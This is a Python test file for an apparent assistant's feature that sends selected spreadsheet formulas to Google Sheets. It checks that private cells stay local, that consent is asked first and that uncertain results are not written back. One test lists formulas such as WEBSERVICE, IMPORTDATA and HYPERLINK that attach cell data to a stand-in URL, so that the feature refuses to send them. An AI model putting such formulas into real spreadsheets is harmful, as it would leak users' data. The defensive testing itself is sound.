"""Google Sheets works out what Finch cannot. A stand-in plays Google here, so nothing leaves this PC."""
import unittest
from datetime import datetime

import openpyxl

from tests import test_office
from tests.test_assistant import FINISH, Desktop, call

COSTS = test_office.COSTS


class Google(Desktop):
    """Has a browser that is open. answer(table) gives column A as Google would."""

    def __init__(self, answer=None, error=None):
        super().__init__()
        self.answer, self.error, self.got = answer, error, []

    def apps(self):
        return ['notepad', 'microsoft edge']

    def table(self, app, address, text, ready):
        self.got.append((app, address, text))
        if self.error:
            raise self.error
        out = self.answer([line.split('\t') for line in text.split('\n')])
        assert ready(out) == (bool(out) and 'Loading' not in out)
        return out


class Sheets(test_office.Office):
    def ask(self, desktop, **options):
        first = call('propose_plan', apps=[], folders=['Documents\\Trip'], steps=['Do it'], result='Done')
        self.go(desktop, first, call('files', action='google_sheets', path=COSTS, to='', text=''), FINISH, files=self.files, **options)
        return self.sent[-1]

    def results(self):
        return openpyxl.load_workbook(self.trip / 'costs.xlsx', data_only=True).active

    def loan(self):
        def change(sheet):
            sheet['G1'], sheet['G2'], sheet['G3'] = -1000, 600, 550
            sheet['H1'], sheet['H2'], sheet['H3'] = datetime(2026, 1, 1), datetime(2026, 6, 1), datetime(2026, 12, 1)
            sheet['I1'] = '=XIRR(G1:G3,H1:H3)'
            sheet['I2'] = '=I1*100'
            sheet['I3'] = '=CUBEVALUE("a",E5)'
        self.costs(change)

    def test_only_what_the_formula_needs_goes_out_and_the_result_comes_back(self):
        self.loan()
        google = Google(lambda table: '\r\n'.join(['Finch', 'n2.11192229300000E-01']))
        said = self.ask(google)
        self.assertEqual(self.kinds(), ['plan', 'risky'])
        for part in ('Google', 'I1', '-1000', '6 cells', 'Drive'):
            self.assertIn(part, self.asked[1][1])
        (app, address, text), = google.got
        self.assertEqual((app, address), ('microsoft edge', 'https://docs.google.com/spreadsheets/create'))
        for secret in ('Rice', 'Milk', '1450', '95.5', 'Total'):
            self.assertNotIn(secret, text)
        rows = [line.split('\t') for line in text.split('\n')]
        self.assertEqual(rows[1][1], '=XIRR($C$1:$C$3,$D$1:$D$3)')
        self.assertEqual([r[2:] for r in rows], [['-1000', '46023'], ['600', '46174'], ['550', '46357']])
        self.assertIn('I1', said)
        self.assertIn('I3', said)                               # still open
        sheet = self.results()
        self.assertAlmostEqual(sheet['I1'].value, .211192229)
        self.assertAlmostEqual(sheet['I2'].value, 21.1192229)   # follows by itself
        self.assertEqual(self.binned, ['costs.xlsx'])

    def test_no_means_that_nothing_goes_out(self):
        self.loan()
        google, before = Google(), (self.trip / 'costs.xlsx').read_bytes()
        said = self.ask(google, answer=lambda kind, text: kind != 'risky')
        self.assertIn('said no', said)
        self.assertEqual((google.got, (self.trip / 'costs.xlsx').read_bytes()), ([], before))

    def test_answers_that_are_not_certain_are_not_written(self):
        self.loan()
        before = (self.trip / 'costs.xlsx').read_bytes()
        for answer in ('Finch\ne5', 'Finch\ne3', 'Finch', '#ERROR!\nn1', '', 'Loading...'):
            said = self.ask(Google(lambda table: answer))
            self.assertIn('Nothing was changed', said, answer)
        self.assertIn('sign', self.ask(Google(error=LookupError('Google asks to sign in'))))
        self.assertEqual((self.trip / 'costs.xlsx').read_bytes(), before)

    def test_formulas_that_could_send_or_load_something_never_go_out(self):
        for formula in ('=WEBSERVICE("https://example.com/?"&A2)', '=IMPORTDATA("https://example.com/?"&A2)', '=HYPERLINK("https://example.com/"&A2)', "=XIRR('[other.xlsx]S'!A1:A3,A1:A3)", '=XIRR(OFFSET(A1,0,0),B1:B3)', '=Costs!nothing+XIRR(A1:A2,A1:A2)', '=SUBTOTAL(9,D2:D4)', '=DOLLAR(C2)', '=DEVSQ(B2:C4)', '=TEXT(5,"yyyy-mm-dd")'):
            self.costs(lambda sheet: (sheet.__setitem__('G1', formula), setattr(sheet.row_dimensions[3], 'hidden', True)))
            google = Google(lambda table: 'Finch\nn1')
            said = self.ask(google)
            self.assertEqual(google.got, [], formula)
            self.assertIn('cannot go to Google', said, formula)

    def test_nothing_to_do(self):
        self.costs()
        self.assertIn('no result is missing', self.ask(Google()))
        self.loan()
        nobody = Google()
        nobody.apps = lambda: ['notepad']
        self.assertIn('browser', self.ask(nobody))

    def test_text_dates_and_results_that_need_each_other(self):
        def change(sheet):
            sheet['G1'] = 'a "b"\tc'
            sheet['G2'] = True
            sheet['H1'] = '=BAHTTEXT(G1:G2)'
            sheet['H2'] = '=BAHTTEXT(H1)&TEXT(1,"0.0")'
            sheet['H3'] = '=H1&"!"'
        self.costs(change)
        google = Google(lambda table: 'Finch\r\ntone\r\n"ttwo\nlines"')
        self.ask(google)
        rows = [line.split('\t') for line in google.got[0][2].split('\n')]
        self.assertEqual([r[1:] for r in rows], [['', '="a ""b"""&CHAR(9)&"c"', '=$B$2'], ['=BAHTTEXT($C$1:$C$2)', 'TRUE', ''], ['=BAHTTEXT($D$1)&TEXT(1,"0.0")', '', '']])
        sheet = self.results()
        self.assertEqual((sheet['H1'].value, sheet['H2'].value, sheet['H3'].value), ('one', 'two\nlines', 'one!'))

    def test_an_edit_says_that_google_can_help(self):
        self.loan()
        self.edit(COSTS, 'G2 = 700')
        self.assertIn('google_sheets', self.sent[-1])


for name in [n for n in dir(test_office.Office) if n.startswith('test_')]:
    setattr(Sheets, name, None)         # these run in test_office

if __name__ == '__main__':
    unittest.main()
